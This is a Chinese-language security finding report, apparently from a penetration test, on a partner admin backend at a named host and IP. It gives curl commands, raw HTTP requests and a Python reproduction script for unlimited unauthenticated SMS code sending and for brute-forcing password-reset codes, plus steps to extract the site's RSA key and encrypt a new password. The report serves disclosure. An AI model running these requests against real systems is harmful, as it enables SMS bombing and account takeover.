# 合伙人后台(channel) 找回口令链路免登录可达 + 发码无频控 + 改密验证码无次数限制

## 0. 结论速览

- 目标：`aeget-partner.linkdevnetwork.com`（elastic ingress vhost，固定 IP `16.163.16.230`）
- 后端：bikoko-admin 合伙人管理后台（SPA 前端 + Spring Boot / Spring Security）
- 面：共枚举 93 条 `/channel|/admin` 管理路由，**84 条被 Spring Security 前缀级 403**，但两条在**白名单**，无需任何 token / cookie / geetest / judgeToken：
  - `POST /channel/verify/verify-code/send` —— 任意非空 username 发码成功，**无频控**
  - `POST /channel/login/changePassword` —— 接受 `{account,newPwd,newPwdCheck,code}`，6 位短信码**无次数上限**
- 组合效果：任意 partner 账号 **短信轰炸 + 改密验证码 1e6 空间在线爆破** 的免登录攻击面。
- 边界：本轮**未取得一次正确 code**，"改密落库 / 账号真正被接管"是链路上的推结论；两条端点的免登录可达、无频控、无锁定是实测。

## 1. 前置条件

1. DNS 解析 `aeget-partner.linkdevnetwork.com → 16.163.16.230`，或直接 `--resolve` 固定（该 IP 为 elastic ingress，泛解析，必须靠 Host/SNI 命中 vhost）。
2. **所有请求必须带 `tenantId: 3`**（dev 租户）。缺这个头，连白名单路由也返回 403 —— 这是最容易误判成"接口不存在"的坑。
3. 改密端点的 `newPwd` / `newPwdCheck` 必须用前端 1024bit RSA 公钥加密：
   - 公钥从前端 bundle 里取（`MIGf...` 开头的 base64，导出成 PEM）
   - 填充 `PKCS#1 v1.5`
   - 明文按 **117 字节**分段（128 − 11 = 117），每段各自加密后 **base64**，多段用英文逗号 `,` 拼接
4. 无需 token / Cookie / geetest / judgeToken。

## 2. 发码端点：免登录 + 无频控

### 2.1 正常调用（阳性）

```http
POST /channel/verify/verify-code/send?username=13000000000&telCountryCode=86 HTTP/1.1
Host: aeget-partner.linkdevnetwork.com
tenantId: 3
Origin: https://aeget-partner.linkdevnetwork.com
Content-Length: 0
```

响应：`HTTP/1.1 200`，63B

```json
{"returnCode":0,"msgInfo":"success","error":null,"result":true}
```

curl 版：

```bash
IP=16.163.16.230
VH=aeget-partner.linkdevnetwork.com
curl -sk --resolve $VH:443:$IP -X POST \
  "https://$VH/channel/verify/verify-code/send?username=13000000000&telCountryCode=86" \
  -H 'tenantId: 3' -H "Origin: https://$VH" -H 'Content-Length: 0'
```

### 2.2 阴性对照（证明服务端只判"非空"）

`username=`（空）：

```http
POST /channel/verify/verify-code/send?username=&telCountryCode=86 HTTP/1.1
Host: aeget-partner.linkdevnetwork.com
tenantId: 3
```

响应：`200`，98B

```json
{"returnCode":1,"msgInfo":"failure","error":{"code":"E000","msg":"用戶不存在"},"result":null}
```

即：**非空即成功**，不做号码格式校验、不做账号存在性校验。`13000000001`、`abc` 同样是 `result:true`。

### 2.3 频控判定

0.7s 间隔连打 5 次（4.2 秒内 5 次），5/5 全部 `200` + `result:true`，无 429、无"发送过于频繁"文案。

→ 任意号码可被短信轰炸 / 短信成本消耗；同时也是改密链的实时码源。

## 3. 改密端点：免登录 + 验证码无次数上限

### 3.1 请求

```http
POST /channel/login/changePassword HTTP/1.1
Host: aeget-partner.linkdevnetwork.com
tenantId: 3
Content-Type: application/json;charset=UTF-8

{"account":"13000000000","newPwd":"<RSA-enc 117B base64>","newPwdCheck":"<同上>","code":"000000"}
```

响应：`200`，98B

```json
{"returnCode":1,"msgInfo":"failure","error":{"code":"E000","msg":"验证码错误"},"result":null}
```

### 3.2 判据

| 请求 | 响应 | 含义 |
|---|---|---|
| 正确形态 + 错误 code | 200 / 98B `验证码错误` | 进入业务逻辑，码错 |
| `account=zzz_nouser` + 错误 code | `用户名密码错误` | 不存在账号不会先回"用户不存在" |
| `code=null` | 500 | 参数缺失 |
| `code=[]` / `code={}` | 400 | 类型校验，无类型混淆绕过 |
| `code=0` / `true` / `"0"` | 仍 `验证码错误` | 弱类型绕过不成立 |
| 不带 `tenantId` | 403 | 租户头缺失 |
| 不存在路径如 `/channel/partner/zzqx` | 403 | 403 是**前缀级** Security，不是 handler 缺失 |

- 验证码校验**先于**账号存在性校验 → 无账号枚举，但也说明错误 code 不会因账号不存在而短路。
- 连续 19 个不同错误码（6 个常见码 + 12 个随机 6 位，含 000000/123456/111111/888888/666666/999999），**逐字节相同**的 98B 响应：无锁定、无次数上限、无验证码刷新提示。

### 3.3 爆破面

- 前端 `maxlength=6`，码空间 1e6。
- 无频控 → 可在单账号上连续尝试。
- 结合 2.x 的无频控发码，构成"任意 partner 账号改密"的在线爆破链。

## 4. RSA 构造（补齐 newPwd）

```bash
# 1) 从前端 bundle 提公钥
curl -sk "https://$VH/assets/index-<hash>.js" | grep -oE 'MIGf[A-Za-z0-9+/=]{100,}' | head -1 > pub.b64
# 2) 转 PEM
(echo "-----BEGIN PUBLIC KEY-----"; fold -w64 pub.b64; echo "-----END PUBLIC KEY-----") > pub.pem
# 3) 117 字节分段 + PKCS#1 v1.5 加密 + base64 + 逗号拼接
python3 - <<'PY'
import base64, subprocess
pwd = b"MyNewPassw0rd!"          # 明文
chunks = [pwd[i:i+117] for i in range(0, len(pwd), 117)] or [b""]
out = []
for i, c in enumerate(chunks):
    open(f"/tmp/c{i}", "wb").write(c)
    e = subprocess.run(["openssl","pkeyutl","-encrypt","-pubin","-inkey","pub.pem",
                        "-pkeyopt","rsa_padding_mode:pkcs1","-in",f"/tmp/c{i}"],
                       capture_output=True).stdout
    out.append(base64.b64encode(e).decode())
print(",".join(out))
PY
```

## 5. 复现脚本骨架（Python）

```python
import base64, json, subprocess, requests

VH  = "aeget-partner.linkdevnetwork.com"
IP  = "16.163.16.230"
H   = {"tenantId": "3", "Origin": f"https://{VH}"}
URL = f"https://{VH}"
# requests 走 --resolve 等价：把域名指到 IP
import urllib3, socket
_orig = socket.getaddrinfo
socket.getaddrinfo = lambda h, p, *a, **k: _orig(IP, p, *a, **k)

# 1) 发码
r = requests.post(f"{URL}/channel/verify/verify-code/send",
                  params={"username": "13000000000", "telCountryCode": "86"},
                  headers=H, timeout=10)
print(r.status_code, r.text)
# 判据：200 且 "result":true

# 2) 改密（newPwd 由第 4 节的 RSA 片段生成）
rsa = "<base64,base64,...>"
body = {"account": "13000000000", "newPwd": rsa, "newPwdCheck": rsa, "code": "000000"}
r = requests.post(f"{URL}/channel/login/changePassword",
                  headers={**H, "Content-Type": "application/json;charset=UTF-8"},
                  data=json.dumps(body), timeout=10)
print(r.status_code, r.text)
# 错误码判据：98B / {"code":"E000","msg":"验证码错误"}
```

## 6. 失败时的常见原因

1. **403**：先确认 `tenantId` 头；再确认 Host/SNI 是否命中该 vhost（裸 IP 通常证书错或落到默认站）。
2. **403 误判为"接口不存在"**：拿不存在路径对照，同样 403 → 前缀级 Security。
3. **改密返回 500 / 结构异常**：`newPwd` 没有按 117 字节分段、或没用 PKCS#1 v1.5、或 base64 未用逗号拼接。
4. **改动 account 得到"用户名密码错误"**：说明该账号在此租户下不存在，换真实 partner 手机号。
5. **想用 code=null 跳过校验**：500，不是绕过。

## 7. 待补

- 正确 code 未取得，"改密成功包体 / 改密后登录验证"未实测，接管结论按链路推断。
- 未确认发码是否真的落到运营商（只确认接口返回 success、无频控）。
